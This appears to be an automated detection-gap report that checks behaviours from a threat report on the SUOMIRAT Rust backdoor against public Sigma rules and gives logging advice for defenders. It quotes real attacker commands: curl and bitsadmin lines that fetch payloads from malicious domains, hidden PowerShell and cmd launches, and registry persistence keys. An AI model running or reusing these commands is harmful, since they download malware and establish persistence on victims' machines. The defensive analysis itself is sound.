---
title: "Rule check: SUOMIRAT: Meet the Rust backdoor distributed via KongTuke with worm capabilities"
date: 2026-12-23
type: report
description: 13 behaviors from Elastic Security Labs, replayed against public Sigma rules. Eight without an alerting rule.
tags:
  - cybersecurity
  - threathunting
  - windows
reports:
  - 2026-12-18-elastic-labs-suomirat-meet-the-rust-backdoor-distributed-via-kongtuke-with
programs:
  - curl.exe
  - cmd.exe
assisted: false
sigma: 7e5653f48a85fd2e12f79f2ead7451776e49dce0
---

Elastic Security Labs published [SUOMIRAT: Meet the Rust backdoor distributed via KongTuke with worm capabilities](https://www.elastic.co/security-labs/threat-command/suomirat-rust-backdoor-clickfix-kongtuke) on December 18, 2026. It quotes 13 commands, scripts and registry paths. HuntDeck replayed each one against 2,358 public Sigma rules. Of those, five trigger an alerting rule, three trigger only low-level or hunting rules, one triggers nothing and four depend on detail the report leaves out.

## What was reported

In the publisher's words:

> Elastic Security Labs Threat Command tracks SUOMIRAT, a new Rust-based backdoor delivered via ClickFix lures using the traffic distribution system, KongTuke, in REF1732.

## What public rules miss

Four of the six are below. The full list is on the [evidence page](https://cybrintl.github.io/huntdeck/reports/2026-12-18-elastic-labs-suomirat-meet-the-rust-backdoor-distributed-via-kongtuke-with/).

### curl -sSL

```text
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o vclreg.exe https://syncservice9638.com/ue/x/1NbFtKtI <nul
curl.exe -sSL --http1.1 --ssl-no-revoke --max-time 90 -o vclx370.bpl https://syncservice9638.com/ue/b/1NbFtKtI <nul
```

Only [File Download Via Curl.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules-threat-hunting/windows/process_creation/proc_creation_win_curl_download.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=9a517fca-4ba3-4629-9278-a68694697b81)) by Florian Roth (Nextron Systems) fires, and it is published as a hunting rule. It will not page anyone in a normal deployment. The nearest rule is [File Download From IP URL Via Curl.EXE](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_curl_download_direct_ip_exec.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=9cc85849-3b02-4cb5-b371-3a1ff54f2218)) by Nasreddine Bencherchali (Nextron Systems). It wants the command line to match `://[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}`, and the reported text does not.

**Baseline.** Developer machines and some agents. It ships with Windows, so its presence means nothing.

**Worth a look.** Output written to ProgramData, Temp or Public, uploads by POST or PUT, and use by accounts that do not write code.

**Where to look.** You need process creation with the full command line: Security event 4688, with "Include command line in process creation events" enabled; Sysmon event 1; Defender XDR DeviceProcessEvents. Event 4688 omits the command line by default. Confirm the policy before reading an empty result as good news. Strings worth searching together: `curl.exe`, `--ssl-no-revoke` and `--max-time`.

### IdentityCRL\StoredIdentities

```text
HKCU\Software\Microsoft\IdentityCRL\StoredIdentities
```

This passes through the public rule set without a match.

**Where to look.** You need registry value writes: Sysmon event 13; Security event 4657, with a SACL on the key; Defender XDR DeviceRegistryEvents. Sysmon records only the keys its configuration includes. None of these logs show a key that was only read, so check in the report what the attacker did with it.

### Active Setup\Installed Components

```text
HKLM\Software\Microsoft\Active Setup\Installed Components
```

This one is conditional. [Run Once Task Configuration in Registry](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/registry/registry_event/registry_event_runonce_persistence.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=c74d7efc-8826-45d9-b8bb-f04fac9e4eff)) by Avneet Singh may fire, but the answer turns on the full registry path, which the report does not give.

Published content on the same behavior, matched by text and not evaluated here:

- Splunk rule: [Active Setup Registry Autostart](https://github.com/splunk/security_content/blob/develop/detections/endpoint/active_setup_registry_autostart.yml), which also names `active setup\installed components`
- Elastic rule: [Uncommon Registry Persistence Change](https://github.com/elastic/detection-rules/blob/main/rules/windows/persistence_registry_uncommon.toml), which also names `active setup\installed components`

### CurrentVersion\Windows

```text
HKCU\Software\Microsoft\Windows NT\CurrentVersion\Windows
```

This one is conditional. [Suspicious Application Allowed Through Exploit Guard](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/registry/registry_set/registry_set_exploit_guard_susp_allowed_apps.yml) ([KQL](https://cybrintl.github.io/huntdeck/rules/?q=42205c73-75c8-4a63-9db1-e3782e06fda0)) by Nasreddine Bencherchali (Nextron Systems) may fire, but the answer turns on the full registry path, which the report does not give. HuntDeck has it from two reports, the first from September 29, 2025.

## What public rules catch

Check that these are deployed before spending time on the gaps.

| Reported | Earliest rule that fires | KQL | Level | Rule created |
| --- | --- | --- | --- | --- |
| `Start-Process -WindowStyle Hidden -FilePath 'powershell' -ArgumentList '-c', ...` | [Suspicious PowerShell WindowStyle Option](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/powershell/powershell_script/posh_ps_susp_windowstyle.yml) | none | medium | 2021-10-20 |
| `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run` and one similar | [CurrentVersion Autorun Keys Modification](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/registry/registry_set/registry_set_asep_reg_keys_modification_currentversion.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=20f0ee37-5942-4e45-b7d5-c5b5db9df5cd) | medium | 2019-10-25 |
| `cmd /c start "" /min cmd /c bitsadmin /transfer j https://linktrust1611.com/ ...` | [File Download Via Bitsadmin](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_bitsadmin_download.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=d059842b-6b9d-4ed1-b5c3-5b89143c6ede) | medium | 2017-03-09 |
| `cmd /c start /wait /min cmd /c "cd %APPDATA%\Microsoft\Windows\Themes&(echo. ...` | [Cmd Launched with Hidden Start Flags to Suspicious Targets](https://github.com/SigmaHQ/sigma/blob/7e5653f48a85fd2e12f79f2ead7451776e49dce0/rules/windows/process_creation/proc_creation_win_cmd_launched_with_hidden_start_flag.yml) | [KQL](https://cybrintl.github.io/huntdeck/rules/?q=5a6b7c8d-9e0f-1a2b-3c4d-5e6f7a8b9c0d) | medium | 2026-01-24 |

The KQL runs in Microsoft Defender XDR, and in Microsoft Sentinel when the Defender tables are connected. It is the Sigma rule in another language, translated by pySigma.

ATT&CK techniques taken from the tags on the matching Sigma rules: [T1036.003](https://attack.mitre.org/techniques/T1036/003/), [T1082](https://attack.mitre.org/techniques/T1082/), [T1105](https://attack.mitre.org/techniques/T1105/), [T1112](https://attack.mitre.org/techniques/T1112/), [T1197](https://attack.mitre.org/techniques/T1197/), [T1547.001](https://attack.mitre.org/techniques/T1547/001/), [T1564.003](https://attack.mitre.org/techniques/T1564/003/), [T1685](https://attack.mitre.org/techniques/T1685/).

## Limits

These results describe rule logic against reported text. Your field mappings, exclusions and log coverage decide what happens in production.

Compiled by [HuntDeck](https://cybrintl.github.io/huntdeck/), an open-source pipeline, from public reporting and [SigmaHQ commit 7e5653f](https://github.com/SigmaHQ/sigma/tree/7e5653f48a85fd2e12f79f2ead7451776e49dce0). Sigma rules are credited to their authors under the Detection Rule License. The [method](https://cybrintl.github.io/huntdeck/method/) explains how each verdict is reached.
